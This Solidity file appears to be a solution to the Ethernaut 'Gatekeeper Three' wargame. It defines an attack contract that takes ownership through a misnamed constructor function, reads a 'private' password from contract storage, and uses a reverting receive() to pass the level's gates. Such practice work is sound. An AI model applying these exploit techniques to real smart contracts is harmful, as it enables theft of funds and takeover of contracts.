// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {GatekeeperThree,SimpleTrick} from "z_levels/GatekeeperThree.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract GatekeeperThreeScript is Script{

//     GatekeeperThree public gkt = GatekeeperThree(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external{

//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         gkt.construct0r();
//         gkt.createTrick();
//         uint256 password = vm.load(gkt.trick(),2);
//         gkt.getAllowance(password);
//         gkt.call{value:0.001 ether}(""); // If the send() from contract does not revert with false tyen create a Attack contarct instead.
//         gkt.enter();
//         vm.stopBroadcast();
//     }
// }


contract GatekeeperThreeHack{

    GatekeeperThree gkt;

    constructor(address _target){
        gkt = GatekeeperThree(payable(_target));
    }

    function attack1() external{
        gkt.construct0r();
        gkt.createTrick();
        // uint256 password = vm.load(gkt.trick(),2);
    }

    function attack2(uint256 password) external {
        gkt.getAllowance(password);
        address(gkt).call{value:0.002 ether}(""); // If the send() from contract does not revert with false tyen create a Attack contarct instead.
        gkt.enter();
    }

    receive() external payable { 
        revert();
    }

    function checkPassword(uint256 _password) external returns(bytes memory){

        // (bytes memory data1) = abi.encodeWithSelector(bytes4(keccak256("checkPassword(uint256)")),_password);

        SimpleTrick trick = gkt.trick();
        (bool success,bytes memory data) = address(trick).call(abi.encodeWithSelector(bytes4(keccak256("checkPassword(uint256)")),_password));
        require(success,"Cp Failed");
        return data;
    }
}